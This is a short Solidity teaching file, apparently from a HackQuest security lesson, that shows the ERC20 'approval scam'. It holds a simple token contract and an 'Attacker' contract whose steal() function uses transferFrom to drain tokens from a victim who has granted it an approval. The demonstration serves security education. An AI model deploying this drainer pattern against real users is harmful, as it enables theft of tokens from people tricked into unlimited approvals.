// SPDX-License-Identifier: MIT
// Concept: Approval scam – infinite ERC20 approval exploited by attacker.
// Description: If a user approves an attacker contract for type(uint256).max,
//              the attacker can drain all tokens at any time.
// Lesson: HackQuest - Security - Approve Scam

pragma solidity ^0.8.20;

import "@openzeppelin/contracts/token/ERC20/ERC20.sol";

contract MyToken is ERC20 {
    constructor() ERC20("MyToken", "MTK") {
        _mint(msg.sender, 1000 * 10 ** decimals());
    }
}

/// @notice Attacker drains victim's tokens after victim approved this contract.
contract Attacker {
    function steal(address token, address victim, uint256 amount) external {
        // Requires victim already called token.approve(address(this), amount).
        IERC20(token).transferFrom(victim, address(this), amount);
    }
}
